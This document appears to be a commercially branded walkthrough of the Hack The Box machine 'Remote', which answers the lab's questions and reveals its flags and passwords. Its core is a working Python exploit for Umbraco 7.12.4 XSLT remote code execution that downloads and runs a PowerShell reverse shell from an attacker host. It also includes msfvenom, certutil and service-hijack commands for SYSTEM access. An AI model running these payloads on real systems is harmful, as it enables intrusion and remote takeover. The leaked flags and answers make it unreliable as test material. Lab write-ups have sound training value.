# ⚡ SecLabs Playbook: Remote

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Windows-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Easy-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Remote** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Remote` |
| **Platform** | Hack The Box |
| **OS** | Windows |
| **Tier** | Easy |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** What service runs on port 2049?

* **Observed Evidence / Output:** mountd

![step_01.png](./images/step_01.png)

![step_02.png](./images/step_02.png)

**Before we proceed enumerating other services, nmap reveals that anonymous login is allowed for FTP. How many files are available over anonymous FTP?**

* **Observed Evidence / Output:** 0

![step_03.png](./images/step_03.png)

**On TCP port 80 we can see a web store. What is the name of the content management system (CMS) present on Remote?**

* **Observed Evidence / Output:** /umbraco

![step_04.png](./images/step_04.png)

**Since FTP yielded no results we shift our attention over to NFS shares. What is the name of the directory that is available on NFS? (Don't include a leading /)**

* **Observed Evidence / Output:** site_backups

![step_05.png](./images/step_05.png)

**After mounting the "site_backups" share we realize that an "Umbraco" directory exists inside it. Local installation files sometimes include sensitive information like passwords, usernames, e-mails, etc. What is the name of the file that includes the password for the "admin" user?**

* **Observed Evidence / Output:** umbraco.sdf

![step_06.png](./images/step_06.png)

**No clear-text passwords were available on that file. But, we managed to grab some password hashes. What is the clear text password of the "admin" user?**

* **Observed Evidence / Output:** baconandcheese

![step_07.png](./images/step_07.png)

> **Assessment Query / Target Milestone:** What version of Umbraco is running on the remote machine?

* **Observed Evidence / Output:** 7.12.4

![step_08.png](./images/step_08.png)

```jsx
import requests
from bs4 import BeautifulSoup

login = "admin@htb.local"
password = "baconandcheese"
host = "http://10.10.10.180"
command = "IEX (IWR http://10.10.14.8/Invoke-PowerShellTcp.ps1 -UseBasicParsing)"

payload = f"""\
<?xml version="1.0"?>
<xsl:stylesheet version="1.0"
    xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
    xmlns:msxsl="urn:schemas-microsoft-com:xslt"
    xmlns:csharp_user="http://csharp.mycompany.com/mynamespace">
  <msxsl:script language="C#" implements-prefix="csharp_user">
    public string xml() {{
      string cmd = "{command}";
      System.Diagnostics.Process proc = new System.Diagnostics.Process();
      proc.StartInfo.FileName = "powershell.exe";
      proc.StartInfo.Arguments = cmd;
      proc.StartInfo.UseShellExecute = false;
      proc.StartInfo.RedirectStandardOutput = true;
      proc.Start();
      string output = proc.StandardOutput.ReadToEnd();
      return output;
    }}
  </msxsl:script>
  <xsl:template match="/">
    <xsl:value-of select="csharp_user:xml()"/>
  </xsl:template>
</xsl:stylesheet>
"""

url_login = host + "/umbraco/backoffice/UmbracoApi/Authentication/PostLogin"
loginfo = { "username": login, "password": password}
s = requests.session()
r2 = s.post(url_login, json=loginfo)

if "set-cookie" not in r2.headers:
    print("[!] Login failed")
    exit()

url_xslt = host + "/umbraco/developer/Xslt/xsltVisualize.aspx"
r3 = s.get(url_xslt)
soup = BeautifulSoup(r3.text, 'html.parser')
VIEWSTATE = soup.find(id="__VIEWSTATE")['value']
VIEWSTATEGENERATOR = soup.find(id="__VIEWSTATEGENERATOR")['value']
UMBXSRFTOKEN = s.cookies['UMB-XSRF-TOKEN']
headers = {'UMB-XSRF-TOKEN': UMBXSRFTOKEN}

data = {
    "__EVENTTARGET": "",
    "__EVENTARGUMENT": "",
    "__VIEWSTATE": VIEWSTATE,
    "__VIEWSTATEGENERATOR": VIEWSTATEGENERATOR,
    "ctl00$body$xsltSelection": payload,
    "ctl00$body$contentPicker$ContentIdValue": "",
    "ctl00$body$visualizeDo": "Visualize+XSLT"
}

r4 = s.post(url_xslt, data=data, headers=headers)
soup = BeautifulSoup(r4.text, 'html.parser')
CMDOUTPUT = soup.find(id="result").getText()
print(CMDOUTPUT)

```

![step_09.png](./images/step_09.png)

**Submit the flag located on the public user's desktop.**

* **Observed Evidence / Output:** 8a3df1fd74f80fc0127ba1f93cf70ffd

![step_10.png](./images/step_10.png)

**After getting code execution on the system through a vulnerability in Umbraco, what non-default service is running on the system?**

* **Observed Evidence / Output:** TeamViewer7

![step_11.png](./images/step_11.png)

![step_12.png](./images/step_12.png)

> **Assessment Query / Target Milestone:** Which 2019 CVE is related to this version of TeamViewer?

* **Observed Evidence / Output:** CVE-2019-18988

![step_13.png](./images/step_13.png)

> **Assessment Query / Target Milestone:** What is the password that is extracted by exploiting the TeamViewer vulnerability?

* **Observed Evidence / Output:** !R3m0te!

**Submit the flag located on the administrator's desktop.**

* **Observed Evidence / Output:** c17b5141ba1682fdf88be10bc106314e

```jsx
sc.exe qc usosvc
sc.exe stop UsoSvc
msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.8 LPORT=998 -f exe -o win-shell.exe

certutil.exe -urlcache -f http://10.10.14.8/win-shell.exe sh1.exe

sc.exe config usosvc binPath="C:\Users\Public\sh1.exe"

sc.exe start UsoSvc
```

![step_14.png](./images/step_14.png)

![step_15.png](./images/step_15.png)

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Apply zero-trust ingress filtering, patch exposed service to latest vendor release, and mandate MFA. | `powershell -Command "Test-NetConnection -ComputerName $TARGET_IP -Port $EXPOSED_PORT"` |
| **Local Privilege Escalation** | Implement LAPS for local administrator password rotation and audit token privileges. | `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
